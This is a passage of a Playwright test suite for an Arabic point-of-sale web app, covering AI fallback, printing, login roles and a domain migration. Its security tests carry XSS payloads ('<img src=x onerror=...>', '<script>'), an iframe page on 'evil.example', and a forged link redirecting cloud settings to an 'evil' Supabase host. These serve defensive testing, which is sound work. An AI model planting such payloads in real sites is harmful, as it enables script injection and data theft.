      out.push(((D.meta.aimem||{}).list||[]).map(x=>x.t).join(),V.aiH.some(m=>m.parts.some(p=>p.inlineData)),aiSys().includes('الموسم الأقوى هو الشتاء'));
      return out}""")
    assert r == [True, True, True, True, 30, 33, True, 'الموسم الأقوى هو الشتاء', False, True], r
    assert any(p.get('inlineData', {}).get('mimeType') == 'audio/wav' for c in calls for m in c['contents'] for p in m['parts']), 'no audio sent'
    assert calls[1]['contents'][1]['parts'][0].get('thoughtSignature') == 'sig1' and 'functionResponse' in calls[1]['contents'][2]['parts'][0], calls[1]['contents']
    left = en_left(pg, [['ai', "V.tab='ai';V.aiSet=false;V.aiH=[];render(true)"], ['ai set', "V.aiSet=true;render(true)"]])
    assert left == [], left[:15]

@test('المساعد الذكي: إذا النموذج مشغول عند Google (503) بيجرّب نموذج ثاني لحاله وبيكمّل الجواب (v306)')
def t_ai_busy(pg):
    seen = []
    def route(r):
        u = r.request.url
        if u.startswith('file:'): return r.continue_()
        if 'generativelanguage' not in u: return r.abort()
        seen.append(u.split('/models/')[1].split(':')[0])
        if 'gemini-busy' in u:
            return r.fulfill(status=503, content_type='application/json', body=json.dumps({'error': {'code': 503, 'message': 'This model is currently experiencing high demand.', 'status': 'UNAVAILABLE'}}))
        r.fulfill(status=200, content_type='application/json', body=json.dumps({'candidates': [{'content': {'role': 'model', 'parts': [{'text': 'تمام'}]}}]}))
    pg.route('**/*', route)
    pg.evaluate("()=>{localStorage.removeItem('aich');V.aiH=null;V.aiM=null;V.li=true;D.meta.ai={k:'t',m:'gemini-busy',ms:['gemini-busy','gemini-ok']};A.tab({id:'ai'});render(true);document.querySelector('#aiq').value='مرحبا'}")
    pg.evaluate("()=>A.aisend()")
    pg.wait_for_timeout(2500)
    r = pg.evaluate("()=>[V.aiErr||'',V.aiH.length,V.aiH[1]&&V.aiH[1].parts[0].text,V.aiM]")
    assert r == ['', 2, 'تمام', 'gemini-ok'] and seen == ['gemini-busy', 'gemini-ok'], (r, seen)

@test('طباعة فاتورة المشتريات بنفس شكل فاتورة المبيعات: ورقة 80mm (مش A4)، أعمدة Item/Qty/Cost/Total، وGrand Total تحت (v307)')
def t_pur_print(pg):
    r = pg.evaluate("""()=>{put('items','pp1',{name:'قميص طباعة',tag:4141,price:20,cost:8,qty:0});put('purchases','ppx',{no:77,ts:Date.now(),sup:'مورد',lines:[{id:'pp1',n:'قميص طباعة',q:3,p:8}],total:24});
      window.winPrint=()=>{window.__w=document.querySelector('#rc').classList.contains('wide')};printPur(D.purchases.ppx);const h=document.querySelector('#rc').innerHTML,t=document.querySelector('#rc').textContent;
      return [window.__w,/Grand Total/.test(t),/Item\\s*Qty\\s*Cost\\s*Total/.test(t),/#4141/.test(t),/Pieces\\s*3/.test(t),/Unit Cost/.test(t),h.includes('border-top:1.5px solid #000')]}""")
    assert r == [False, True, True, True, True, False, True], r

@test('الحفظ على النت: «نموذج Excel» للمشتريات بينزل ملف فعلاً (كان يفشل لأنه الحفظ موجود بس بنسخة الوندز) (v308)')
def t_dl_web(pg):
    pg.evaluate("()=>{V.li=true;A.tab({id:'buy'});V.pn=false;V.pv=null;render(true)}")
    with pg.expect_download(timeout=8000) as d:
        pg.click('#main [data-a=ptpl]')
    assert d.value.suggested_filename == 'purchases-template.xlsx', d.value.suggested_filename

@test('نموذج Excel للمشتريات فاضي (العناوين بس)، وبعد ما ينعبّى بيستورد عادي (v309)')
def t_pur_tpl_empty(pg):
    r = pg.evaluate("""async()=>{V.li=true;put('items','te1',{name:'قميص نموذج',tag:5151,price:20,cost:0,qty:0});
      let got=null;const old=window.dlSave;window.dlSave=async o=>{got=o};try{await A.ptpl()}finally{window.dlSave=old}
      if(!got)return 'no file';const wb=await XLSX.read(new Uint8Array(await got.data.arrayBuffer()),{type:'array'}),rows=XLSX.utils.sheet_to_json(wb.Sheets[wb.SheetNames[0]],{header:1,defval:''});
      return [got.filename,rows.length,rows[0].join('|')==IMP.pur.h.join('|')]}""")
    assert r == ['purchases-template.xlsx', 1, True], r

@test('طبقات التصميم القديمة نظيفة: #ui35css موجود مرة وحدة، وقواعد الطبقات ٣–٨ قلّت (الميتة انشالت) (v322)')
def t_theme_layers(pg):
    r = pg.evaluate("""()=>{let n=0;const c=l=>{for(const x of l){if(x.type==4)c(x.cssRules);else n++}};for(const id of ['ui35css','ui35b','ui35c','ui35d','ui35e','ui35f'])c(document.getElementById(id).sheet.cssRules);
      return [document.querySelectorAll('#ui35css').length,n<=180,n]}""")
    assert r[:2] == [1, True], r

@test('مؤشر المبيعات والمحاسبة: سنة ناقصة (0002) أو زايدة خانة ما بتوقّف الشاشة، والفترة الصحيحة بتطلع (v370)')
def t_kpi_year(pg):
    r = pg.evaluate("""()=>{V.li=true;const k=[V.kf,V.kt,V.kg,V.af,V.at],out=[];const go=(f,t,g)=>{V.kf=f;V.kt=t;V.kg=g;const t0=performance.now();let h;try{h=kpiBody()}catch(x){h='ERR '+x.message}return [h.includes('اختر فترة صحيحة'),h.startsWith('ERR'),performance.now()-t0<1500]};
      out.push(go('0002-01-01','2026-12-01','d'),go('0202-01-01','2026-12-01','d'),go('2026-01-01','20266-01-01','d'),go('2026-01-01','2026-12-29','d'));
      const ar=(f,t)=>{V.af=f;V.at=t;return !!accRange()};out.push(ar('0002-01-01','2026-12-01'),ar('2026-12-01','2026-12-01'),ar('2026-12-02','2026-12-01'));
      [V.kf,V.kt,V.kg,V.af,V.at]=k;return out}""")
    assert r == [[True, False, True]] * 3 + [[False, False, True], False, True, False], r

@test('مؤشر المبيعات: بيطلع لحاله بعد اختيار الفترة، والرسم ما بيطوّل عن 300 بكسل (v323)')
def t_kpi_size(pg):
    pg.set_viewport_size({'width': 1366, 'height': 900})
    r = pg.evaluate("""()=>{V.li=true;V.unlocked=true;V.admOk=true;A.tab({id:'set'});render(true);A.kpipg();A.kpp({id:'30'});
      const c=document.querySelector('#kpb .kchart');return [!!c,c?c.getBoundingClientRect().height<=301:false]}""")
    assert r == [True, True], r

@test('المحاسبة ← المبيعات: جدول «ملخص المبيعات حسب طريقة الدفع» بآخر الصفحة (المبيعات، المردودات، المجموع؛ بدون آجل) (v324)')
def t_acc_paysum(pg):
    r = pg.evaluate("""()=>{V.li=true;V.unlocked=true;V.admOk=true;const t=Date.now();
      put('invs','ps1',{no:8001,ts:t,lines:[{n:'أ',q:1,p:30,c:10}],total:30,pay:{cash:30}});
      put('invs','ps2',{no:8002,ts:t,lines:[{n:'ب',q:1,p:50,c:20}],total:50,pay:{visa:50}});
      put('invs','ps3',{no:1,ret:true,ts:t,lines:[{n:'أ',q:1,p:30,c:10}],total:30,pay:{cash:30}});
      A.tab({id:'acc'});V.af=V.at=dkey(t);render(true);A.acct({id:'sal'});
      const h=[...document.querySelectorAll('#acr h4')].pop();if(!h||!/طريقة الدفع/.test(h.textContent))return 'no table';
      return [...h.nextElementSibling.querySelectorAll('tr')].map(r=>[...r.children].map(c=>c.textContent.replace(/[^\d.\u0600-\u06FFA-Za-z ]/g,'').trim()))}""")
    assert r[0] == ['البند', 'الإجمالي', 'كاش', 'فيزا', 'CliQ', 'عدد الفواتير'], r
    assert r[1][1:] == ['80.000JD', '30.000JD', '50.000JD', '0.000JD', '2'] and r[2][1:] == ['30.000JD', '30.000JD', '0.000JD', '0.000JD', '1'], r
    assert r[3][1:] == ['50.000JD', '0.000JD', '50.000JD', '0.000JD', '3'], r

@test('الانتقال للدومين usesellio.com: البرنامج القديم بيبيّن شريط الانتقال، والكبسة بتنقل إعدادات الجهاز (بدون كلمة السر) للعنوان الجديد؛ ورابط مزوّر ما بيتقبل (v327)')
def t_move_domain(pg):
    import os, mimetypes
    src = os.path.dirname(os.path.abspath(URL.replace('file://', '')))
    def serve(r):
        u = r.request.url.split('#')[0].split('?')[0]
        for pre in ('https://usesellio.com/', 'https://iyadoo.github.io/shop-app/'):
            if u.startswith(pre):
                f = os.path.join(src, u[len(pre):] or 'sales.html')
                if os.path.isfile(f):
                    return r.fulfill(status=200, body=open(f, 'rb').read(), content_type=mimetypes.guess_type(f)[0] or 'application/octet-stream', headers={'Access-Control-Allow-Origin': '*'})
                return r.fulfill(status=404, body='')
        return r.abort()
    ctx = pg.context.browser.new_context(service_workers='block'); ctx.route('**/*', serve); p2 = ctx.new_page()
    try:
        p2.goto('https://iyadoo.github.io/shop-app/sales.html'); p2.wait_for_timeout(2500)
        p2.evaluate("()=>{localStorage.setItem('sbcfg',JSON.stringify({url:'https://kvydljyaxcfcdlsdaijt.supabase.co',key:'anon',email:'a@b.c',pw:'SECRET'}));localStorage.setItem('look','dk');localStorage.setItem('shopdata','{}')}")
        bar = p2.wait_for_selector('#mvbar #mvgo', timeout=8000)
        bar.click(); p2.wait_for_url('https://usesellio.com/**', timeout=8000); p2.wait_for_timeout(1500)
        r = p2.evaluate("()=>[location.host,location.hash,JSON.parse(localStorage.getItem('sbcfg')||'{}').email||'',(localStorage.getItem('sbcfg')||'').includes('SECRET'),JSON.parse(localStorage.getItem('sbcfg')||'{}').users||0,JSON.parse(localStorage.getItem('sbcfg')||'{}').key,!!document.getElementById('mvbar')]")
        # v341: الإعدادات بتنتقل، والجهاز بيصير على حسابات الموظفين (الثيم بييجي من السيرفر بعد الدخول)
        assert r[:6] == ['usesellio.com', '', 'a@b.c', False, 1, 'anon'] and r[6] is False, r
        p3 = ctx.new_page(); p3.goto('https://usesellio.com/sales.html#mv=eyJzYmNmZyI6IntcInVybFwiOlwiaHR0cHM6Ly9ldmlsLnN1cGFiYXNlLmNvXCJ9In0'); p3.wait_for_timeout(1500)
        assert p3.evaluate("()=>JSON.parse(localStorage.getItem('sbcfg')||'{}').url") == 'https://kvydljyaxcfcdlsdaijt.supabase.co'
        ctx2 = pg.context.browser.new_context(service_workers='block'); ctx2.route('**/*', serve); p4 = ctx2.new_page()
        p4.goto('https://usesellio.com/sales.html#mv=eyJzYmNmZyI6IntcInVybFwiOlwiaHR0cHM6Ly9rdnlkbGp5YXhjZmNkbHNkYWlqdC5zdXBhYmFzZS5jb1wiLFwia2V5XCI6XCJ4XCJ9In0'); p4.wait_for_timeout(1500)
        # v341: الرابط ما بيتقبل بدون البرنامج القديم — الجهاز الفاضي بياخد إعدادات المحل الافتراضية (مش المفتاح اللي بالرابط)
        assert p4.evaluate("()=>{const c=JSON.parse(localStorage.getItem('sbcfg')||'{}');return [c.key!=='x',c.key===LIVEKEY,c.users]}") == [True, True, 1], 'accepted without referrer'
        ctx2.close()
    finally:
        ctx.close()

@test('الدومين: usesellio.com/ (بدون sales.html) بيفتح البرنامج بدل صفحة 404، والرابط بعد # بيضل')
def t_root_index(pg):
    import os, mimetypes
    src = os.path.dirname(os.path.abspath(URL.replace('file://', '')))
    def serve(r):
        u = r.request.url.split('#')[0].split('?')[0]
        if u.startswith('https://usesellio.com/'):
            f = os.path.join(src, u[len('https://usesellio.com/'):] or 'index.html')
            if os.path.isfile(f):
                return r.fulfill(status=200, body=open(f, 'rb').read(), content_type=mimetypes.guess_type(f)[0] or 'application/octet-stream')
            return r.fulfill(status=404, body='File not found')
        return r.abort()
    ctx = pg.context.browser.new_context(service_workers='block'); ctx.route('**/*', serve); p2 = ctx.new_page()
    try:
        p2.goto('https://usesellio.com/#x=1'); p2.wait_for_url('https://usesellio.com/sales.html**', timeout=8000)
        assert p2.evaluate("()=>location.pathname+location.hash") == '/sales.html#x=1'
    finally:
        ctx.close()

@test('الدومين: على usesellio.com البرنامج بيفحص رقم النسخة (زي github.io) عشان زر «توجد نسخة جديدة» يطلع (v330)')
def t_domain_updchk(pg):
    import os, mimetypes
    src = os.path.dirname(os.path.abspath(URL.replace('file://', '')))
    def serve(r):
        u = r.request.url.split('#')[0].split('?')[0]
        if u.startswith('https://usesellio.com/'):
            f = os.path.join(src, u[len('https://usesellio.com/'):] or 'sales.html')
            if os.path.isfile(f):
                return r.fulfill(status=200, body=open(f, 'rb').read(), content_type=mimetypes.guess_type(f)[0] or 'application/octet-stream')
            return r.fulfill(status=404, body='')
        return r.abort()
    ctx = pg.context.browser.new_context(service_workers='block'); ctx.route('**/*', serve); p2 = ctx.new_page()
    try:
        p2.goto('https://usesellio.com/sales.html'); p2.wait_for_timeout(7000)
        v = json.load(open(os.path.join(src, 'version.json'), encoding='utf-8'))['version']
        assert p2.evaluate("()=>window.__appVer||0") == v, 'no version check on usesellio.com'
    finally:
        ctx.close()

@test('الموبايل: شاشة التثبيت ما بتطلع أطول من المساحة الظاهرة (شريط المتصفح كان يخبّي آخرها وما تقدر تنزل)')
def t_setup_fit(pg):
    pg.set_viewport_size({'width': 390, 'height': 700})
    try:
        pg.goto(URL); pg.wait_for_timeout(2500)
        r = pg.evaluate("""()=>{const lg=document.getElementById('lg'),sw=document.getElementById('sw');if(!lg||!sw)return 'no-setup';
          lg.style.bottom='120px';sw.scrollTop=1e5;const a=lg.getBoundingClientRect(),b=sw.getBoundingClientRect();
          return [b.top>=a.top-1,b.bottom<=a.bottom+1,sw.scrollHeight>sw.clientHeight]}""")
        assert r == [True, True, True], r
    finally:
        pg.set_viewport_size({'width': 1366, 'height': 800})

@test('الحماية: البرنامج على usesellio.com ما بينعرض جوّا موقع ثاني (بيختفي)، ونسخة التجربة والبرنامج العادي ما بيتأثروا')
def t_no_frame(pg):
    import os, mimetypes
    src = os.path.dirname(os.path.abspath(URL.replace('file://', '')))
    def serve(r):
        u = r.request.url.split('#')[0].split('?')[0]
        if u == 'https://evil.example/':
            return r.fulfill(status=200, content_type='text/html', body='<iframe id=f sandbox="allow-scripts allow-same-origin" src="https://usesellio.com/sales.html" width=800 height=600></iframe><iframe id=g sandbox="allow-scripts allow-same-origin" src="https://usesellio.com/staging/sales.html" width=800 height=600></iframe>')
        if u.startswith('https://usesellio.com/'):
            f = os.path.join(src, u[len('https://usesellio.com/'):].replace('staging/', '', 1) or 'index.html')
            if os.path.isfile(f):
                return r.fulfill(status=200, body=open(f, 'rb').read(), content_type=mimetypes.guess_type(f)[0] or 'application/octet-stream')
            return r.fulfill(status=404, body='')
        return r.abort()
    ctx = pg.context.browser.new_context(service_workers='block'); ctx.route('**/*', serve); p2 = ctx.new_page()
    try:
        p2.goto('https://evil.example/'); p2.wait_for_timeout(3000)
        fr = {f.url.split('usesellio.com')[-1]: f for f in p2.frames if 'usesellio' in f.url}
        a = fr['/sales.html'].evaluate("()=>getComputedStyle(document.documentElement).display")
        b = fr['/staging/sales.html'].evaluate("()=>getComputedStyle(document.documentElement).display")
        p3 = ctx.new_page(); p3.goto('https://usesellio.com/sales.html'); p3.wait_for_timeout(1500)
        c = p3.evaluate("()=>getComputedStyle(document.documentElement).display")
        assert (a, b, c) == ('none', 'block', 'block'), (a, b, c)
    finally:
        ctx.close()

@test('رابط التجربة: usesellio.com/test/ بيفتح على شاشة الدخول ببيانات وهمية، والدخول user / user بس، وما في اتصال بالسحابة؛ والبرنامج الحقيقي ما فيه صندوق تجربة')
def t_test_link(pg):
    import os, mimetypes
    src = os.path.dirname(os.path.abspath(URL.replace('file://', '')))
    cloud = []
    def serve(r):
        u = r.request.url.split('#')[0].split('?')[0]
        if any(h in u for h in ('supabase.co', 'firestore.googleapis', 'identitytoolkit', 'securetoken')):
            cloud.append(u); return r.abort()
        for pre in ('https://usesellio.com/test/', 'https://usesellio.com/'):
            if u.startswith(pre):
                f = os.path.join(src, u[len(pre):] or 'index.html')
                if os.path.isfile(f):
                    return r.fulfill(status=200, body=open(f, 'rb').read(), content_type=mimetypes.guess_type(f)[0] or 'application/octet-stream')
                return r.fulfill(status=404, body='')
        return r.abort()
    ctx = pg.context.browser.new_context(service_workers='block'); ctx.route('**/*', serve); p2 = ctx.new_page()
    try:
        p2.goto('https://usesellio.com/test/'); p2.wait_for_url('**/test/sales.html', timeout=8000); p2.wait_for_selector('#lgp', timeout=10000)
        a = p2.evaluate("()=>[!!window.STAGING,V.lgm,!!document.getElementById('stgbar'),!document.querySelector('#stgbar button')]")
        p2.fill('#lgu', 'user'); p2.fill('#lgp', 'wrong1'); p2.click('.kok'); p2.wait_for_timeout(1500)
        b = p2.evaluate("()=>!!V.li")
        p2.fill('#lgp', 'user'); p2.click('.kok'); p2.wait_for_timeout(2500)
        c = p2.evaluate("()=>[!!V.li,V.staff&&V.staff.name,Object.keys(D.items).length>50,UI().look||'',UI().pri,document.documentElement.dataset.look||'',getComputedStyle(document.documentElement).getPropertyValue('--on').trim()]")
        nc = len(cloud)
        p3 = ctx.new_page(); p3.goto('https://usesellio.com/sales.html'); p3.wait_for_timeout(2000)
        p3.wait_for_selector('#sw,#lg #lgp', timeout=10000)
        d = p3.evaluate("()=>[!!window.STAGING,!!document.querySelector('#sw .swdemo,[data-a=demogo]')]")
        sw = open(os.path.join(src, 'sw.js'), encoding='utf-8').read()
        assert a == [True, 'in', True, True] and b is False and c == [True, 'user', True, '', '#2f3437', '', '#fff'] and d == [False, False] and 'staging|test' in sw and not nc, (a, b, c, d, cloud)
    finally:
        ctx.close()

@test('خانة البحث بشاشة البيع (v353، v367): الضو بيلف لفة وحدة وبيوقف (ما في حركة دايمة بشاشة البيع)، بيكمّل من مكانه لو انرسمت الشاشة، وبيرجع يلف مع الكبس')
def t_search_worm(pg):
    r = pg.evaluate("""async()=>{const w=t=>new Promise(r=>setTimeout(r,t)),sb=()=>document.querySelector('.sbr .sb'),on=()=>sb().classList.contains('sbw'),cs=()=>getComputedStyle(sb(),'::before'),ang=()=>parseFloat(cs().getPropertyValue('--sbw')),o={};
      const ever=()=>document.getAnimations().filter(a=>a.playState=='running'&&a.effect.getTiming().iterations==Infinity).map(a=>a.animationName);
      V.li=true;V.cart=[];sbT=0;A.tab({id:'home'});A.tab({id:'pos'});o.start=[on(),cs().animationName,cs().animationIterationCount,cs().content,cs().pointerEvents];
      await w(900);const a=ang();render(true);await w(60);const b=ang();o.keep=[on(),b>=a,b-a<60];
      await w(2700);o.end=[on(),cs().animationName,ever().length];render(true);await w(50);o.again=on();
      sb().click();await w(50);o.click=on();sbT=0;return o}""")
    pg.evaluate("()=>{sbSpin(true)}")
    pg.emulate_media(reduced_motion='reduce')
    d = pg.evaluate("()=>getComputedStyle(document.querySelector('.sbr .sb'),'::before').display")
    pg.emulate_media(reduced_motion='no-preference')
    assert r['start'] == [True, 'sbw', '1', '""', 'none'] and r['keep'] == [True, True, True], r
    assert r['end'] == [False, 'none', 0] and not r['again'] and r['click'] and d == 'none', (r, d)

@test('الحماية من XSS (v354): أكواد هجوم بكل الخانات النصية (مواد، زبائن، فواتير، المحل، الموظفين) وكل الشاشات بالعربي والإنجليزي ← ولا كود بيشتغل، وبتنعرض كنص')
def t_xss_sweep(pg):
    ctx = pg.context.browser.new_context(viewport={'width': 1366, 'height': 900}); p2 = ctx.new_page()
    p2.on('dialog', lambda d: d.dismiss())
    try:
        p2.goto(URL); p2.wait_for_timeout(2500); p2.evaluate(SETUP)
        r = p2.evaluate(r"""async()=>{window.__x=0;const w=()=>new Promise(r=>setTimeout(r,120));
          const P=['<img src=x onerror="window.__x++">','"><svg onload="window.__x++">',"'><img src=x onerror=window.__x++>",'</textarea><img src=x onerror=window.__x++>','javascript:window.__x++','<script>window.__x++<\/script>'];
          const ids=Object.keys(D.items).slice(0,6);ids.forEach((id,i)=>put('items',id,{...D.items[id],name:P[i%6],code:P[(i+1)%6],grp:P[(i+2)%6],sz:P[i%6],note:P[(i+3)%6]}));
          put('custs','xss1',{name:P[0],phone:P[1],note:P[2]});
          const iv=Object.keys(D.invs).slice(0,5);iv.forEach((k,i)=>put('invs',k,{...D.invs[k],note:P[i%6],cname:P[(i+1)%6],cust:'xss1',by:P[i%6],lines:(D.invs[k].lines||[]).map(l=>({...l,n:P[i%6],name:P[i%6]}))}));
          saveUI({co:P[0],addr:P[1],phone:P[2],foot:P[3]});
          if(D.meta.staff&&D.meta.staff.list)Object.values(D.meta.staff.list).forEach((s,i)=>s.name=P[i%6]);
          V.li=true;V.admOk=true;V.staff=V.staff||{name:P[0],role:'manager'};const seen=[];
          for(const lang of ['ar','en']){saveUI({lang});
            for(const t of ['home','pos','inv','arv','items','buy','stock','stk','lbl','imp','rep','acc','box','cl','set','ai']){V.tab=t;V.q=P[0];render(true);await w();
              if(/&lt;img src=x|<img src=x onerror/.test(document.getElementById('main').innerHTML))seen.push(t)}}
          saveUI({lang:'ar'});V.q='';V.af='2020-01-01';V.at='2030-01-01';
          for(const ac of ['pl','sal','kpi','inv','stk']){V.tab='acc';V.ac=ac;render(true);await w()}
          V.tab='pos';V.cart=[{id:ids[0],q:1,p:5}];render(true);await w();
          for(const k of iv){try{A.vinv({id:k});await w();close()}catch(x){}}
          return [window.__x,seen.includes('pos'),seen.includes('buy'),seen.length]}""")
        assert r[:3] == [0, True, True] and r[3] >= 8, r
    finally:
        ctx.close()

@test('القائمة الجانبية: شاشة POS للموظفين فيها بس البيع وفواتير اليوم، والموظف بيشوف بس المسموح إله')
def t_snv_perm(pg):
    pg.goto(URL + '?m=pos'); pg.wait_for_timeout(2500); pg.evaluate(SETUP)
    a = pg.evaluate("()=>{V.li=true;render(true);return [[...document.querySelectorAll('#snv .snv-ri[data-id]')].map(b=>b.dataset.id),[...document.querySelectorAll('#snv .snv-i[data-a=sngo]')].map(b=>b.dataset.id)]}")
    pg.goto(URL); pg.wait_for_timeout(2500); pg.evaluate(SETUP)
    b = pg.evaluate("""()=>{V.li=true;put('meta','staff',{on:true,list:{k1:{name:'سامي',role:'cashier',active:true}}});V.staff={id:'k1',name:'سامي',role:'cashier'};render(true);
      const ids=[...document.querySelectorAll('#snv .snv-i[data-a=sngo]')].map(b=>b.dataset.id);return [ids.filter(k=>/^[@=#]/.test(k)||['items','buy','stk','rep','acc','set','imp','stock','lbl','arv'].includes(k)),document.querySelector('#snv .snv-me div b').textContent]}""")
    assert a == [['pos', 'inv', '!lang'], ['pos', 'inv', '!lang', '!keys']] and b == [[], 'سامي'], (a, b)

@test('الحسابات (v316): الدخول باسم مستخدم وكلمة مرور؛ رمز الدخول القديم وكلمة سر الإعدادات بيفتحوا حساب المدير؛ المدير بينشئ حسابات مدير أو كاشير من «سجل الحسابات»؛ الكاشير بيع وفواتير بس؛ والدخول بيفتح شاشة البيع')
def t_users(pg):
    def login(u, p, wait=1500):
        if u is not None: pg.fill('#lgu', u)
        pg.fill('#lgp', p); pg.click('#lg [data-k=ok]'); pg.wait_for_timeout(wait)
    pg.evaluate("""async()=>{D.meta.staff=null;D.meta.lp={h:await pinHash('1234'),n:4};D.meta.adm={u:'iyad',h:await pinHash('adm:secret1'),t:1};
      localStorage.removeItem('lgu');localStorage.removeItem('pinlock');V.li=false;V.staff=null;V.lgm='';render(true)}""")
    pg.wait_for_timeout(300)
    a = pg.evaluate("""()=>{const o=(D.meta.staff||{list:{}}).list.owner||{};return [D.meta.staff&&D.meta.staff.u,o.name,o.role,o.h===D.meta.lp.h,o.h2===D.meta.adm.h,
      document.querySelector('#lg h3').textContent==hello(),document.querySelector('#lgu').value,!!document.querySelector('#lg .k')]}""")
    login(None, '1234')
    b = pg.evaluate("""async()=>{let asked=0;const pv=pinVerify;pinVerify=async()=>{asked++;return true};const out=[V.li,V.staff&&V.staff.name,V.tab,can('set'),localStorage.getItem('lgu')];
      A.tab({id:'rep'});out.push(V.tab);A.tab({id:'set'});out.push(V.tab,asked,snOk('@staffpg'));
      let R=null;pinVerify=async(t,x)=>{R=[].concat(x).map(y=>y.name).join();return true};let del=0;cdel('حذف',()=>del++);await new Promise(r=>setTimeout(r,30));out.push(R,del);
      pinVerify=pv;A.logout();return out}""")
    pg.wait_for_timeout(200)
    login(' IYAD ', 'secret1')
    c = pg.evaluate("()=>[V.li,V.staff&&V.staff.role]")
    pg.evaluate("()=>A.logout()"); pg.wait_for_timeout(200)
    login('nobody', '1234', 900)
    c += pg.evaluate("()=>[V.li,document.querySelector('#lg .kmsg').textContent]")
    login('iyad', '1234')
    # سجل الحسابات: إنشاء كاشير
    pg.evaluate("()=>{V.sv='staff';V.tab='set';render(true);A.staffadd()}"); pg.wait_for_timeout(100)
    d = [pg.evaluate("()=>[...document.querySelectorAll('#m [data-k=r] option')].map(o=>o.value).join()")]
    pg.fill('#m [data-k=n]', 'سامي'); pg.select_option('#m [data-k=r]', 'cashier'); pg.fill('#m [data-k=p]', '5555'); pg.fill('#m [data-k=p2]', '5556'); pg.click('#m #ok')
    d.append(pg.evaluate("()=>document.querySelector('#m').style.display"))
    pg.fill('#m [data-k=p2]', '5555'); pg.click('#m #ok'); pg.wait_for_timeout(1200)
    d += pg.evaluate("""()=>{const L=Object.values(D.meta.staff.list);const k=L.find(x=>x.name=='سامي');return [L.length,k&&k.role,!!k&&String(k.h).startsWith('p2$'),
      document.querySelector('#main').textContent.includes('سامي')]}""")
    pg.evaluate("()=>A.staffadd()"); pg.wait_for_timeout(100)
    pg.fill('#m [data-k=n]', 'سامي '); pg.fill('#m [data-k=p]', '1111'); pg.fill('#m [data-k=p2]', '1111'); pg.click('#m #ok'); pg.wait_for_timeout(300)
    d += pg.evaluate("()=>[document.querySelector('#m').style.display,Object.keys(D.meta.staff.list).length]")
    pg.evaluate("()=>{document.querySelector('#m #no').click();A.logout()}"); pg.wait_for_timeout(200)
    login('سامي', '5555')
    e = pg.evaluate("""()=>{const out=[V.li,V.staff.role,V.tab,can('set'),snOk('@staffpg')];A.tab({id:'rep'});out.push(V.tab);A.tab({id:'inv'});out.push(V.tab);A.logout();return out}""")
    pg.wait_for_timeout(200)
    login('iyad', '1234')
    # تغيير كلمة مرور المدير من «تعديل»: بتلغي كلمة سر الإعدادات القديمة
    pg.evaluate("()=>A.staffedit({id:'owner'})"); pg.wait_for_timeout(100)
    pg.fill('#m [data-k=p]', 'newpass'); pg.fill('#m [data-k=p2]', 'newpass'); pg.click('#m #ok'); pg.wait_for_timeout(1200)
    f = pg.evaluate("""async()=>{const o=D.meta.staff.list.owner;return [o.name,'h2' in o,await pinTry('1234',o),await pinTry('newpass',o)]}""")
    # حسابات قديمة (نظام الموظفين كان شغّال) بتضل زي ما هي
    g = pg.evaluate("""()=>{D.meta.staff={on:true,list:{k1:{name:'سامي',role:'cashier',h:'y',n:4,active:true},k2:{name:'أبو أحمد',role:'manager',h:'z',n:4,active:true}}};usrMig();
      const out=[Object.keys(D.meta.staff.list).sort().join(),D.meta.staff.u];
      D.meta.staff=null;D.meta.lp=null;D.meta.adm=null;localStorage.removeItem('pinlock');V.li=false;V.staff=null;V.lgm='';render(true);
      out.push(document.querySelector('#lg h3').textContent,!!document.querySelector('#lgp2'));return out}""")
    pg.fill('#lgu', 'boss'); pg.fill('#lgp', 'abcd'); pg.fill('#lgp2', 'abcd'); pg.click('#lg [data-k=ok]'); pg.wait_for_timeout(1500)
    h = pg.evaluate("""()=>{const o=(D.meta.staff||{list:{}}).list.owner||{};return [V.li,o.name,o.role,V.staff&&V.staff.id,V.tab,!!D.meta.lp]}""")
    assert a == [1, 'iyad', 'manager', True, True, True, 'iyad', False], a
    assert b == [True, 'iyad', 'pos', True, 'iyad', 'rep', 'set', 0, True, 'iyad', 1], b
    assert c == [True, 'manager', False, 'اسم المستخدم أو كلمة المرور غير صحيحة'], c
    assert d == ['cashier,manager', 'flex', 2, 'cashier', True, True, 'flex', 2], d
    assert e == [True, 'cashier', 'pos', False, False, 'pos', 'inv'], e
    assert f == ['iyad', False, False, True], f
    assert g == ['k1,k2', 1, 'أنشئ حساب المدير', True], g
    assert h == [True, 'boss', 'manager', 'owner', 'pos', False], h

@test('سلة المبيعات: البند الجديد بيطلع بحركة ناعمة وراه اللي بعده (staggered)، البنود الظاهرة ما بتتحرك لما تزيد الكمية أو تضيف بند، الفاتورة المعلّقة لما ترجع بنودها بتطلع واحد ورا الثاني، وتقليل الحركة بيوقفها — بكل التصاميم (v310)')
def t_cart_stagger(pg):
    cdp = pg.context.new_cdp_session(pg)
    out = []
    try:
        for look in ['', 'lg', 'dk']:
            o = pg.evaluate("""async l=>{const w=t=>new Promise(r=>setTimeout(r,t)),o=[];saveUI({look:l});V.li=true;V.tab='pos';V.cart=[];render(true);
              /* لكل بند: null = ثابت، أو تأخير حركته بالـ ms */
              const rows=()=>[...document.querySelectorAll('#main .lines .ln')].map(r=>r.classList.contains('nw')?parseFloat(r.style.animationDelay):null);
              A.add({id:'a'});const r1=document.querySelector('#main .lines .ln'),c=getComputedStyle(r1);o.push(rows(),c.animationName,parseFloat(c.animationDuration));
              await w(350);A.add({id:'a'});o.push(rows());A.add({id:'b'});o.push(rows());
              await w(350);A.wait();A.resume({id:Object.keys(D.holds).pop()});render(true);o.push(rows());
              await w(100);render(true);o.push(rows());await w(350);render(true);o.push(rows());V.cart=[];render(true);return o}""", look)
            near = lambda v, x: v is not None and abs(v - x) <= 20
            out.append([near(o[0][0], 0), o[1], o[2] <= 0.3, o[3] == [None], o[4][0] is None and near(o[4][1], 0),
                        near(o[5][0], 0) and near(o[5][1], 45), -250 <= o[6][0] <= -80 and near(o[6][1] - o[6][0], 45), o[7] == [None, None]])
        cdp.send('Emulation.setEmulatedMedia', {'features': [{'name': 'prefers-reduced-motion', 'value': 'reduce'}]})
        pg.wait_for_timeout(80)
        out.append(pg.evaluate("""()=>{saveUI({look:''});V.cart=[];render(true);A.add({id:'a'});return getComputedStyle(document.querySelector('#main .lines .ln')).animationName}"""))
    finally:
        cdp.send('Emulation.setEmulatedMedia', {'features': []})
    assert out == [[True, 'lnin', True, True, True, True, True, True]] * 3 + ['none'], out

@test('سلة المبيعات بالكيبورد: الكبس على السلة بيشغّل ↑ ↓ بين البنود وDelete بيمسح البند المختار؛ الكبس برّاها أو Esc أو الكتابة بالبحث بيوقفه، والكبس على البند ما بيفتح تغيير السعر (زر السعر بيفتحه) (v311)')
def t_cart_keys(pg):
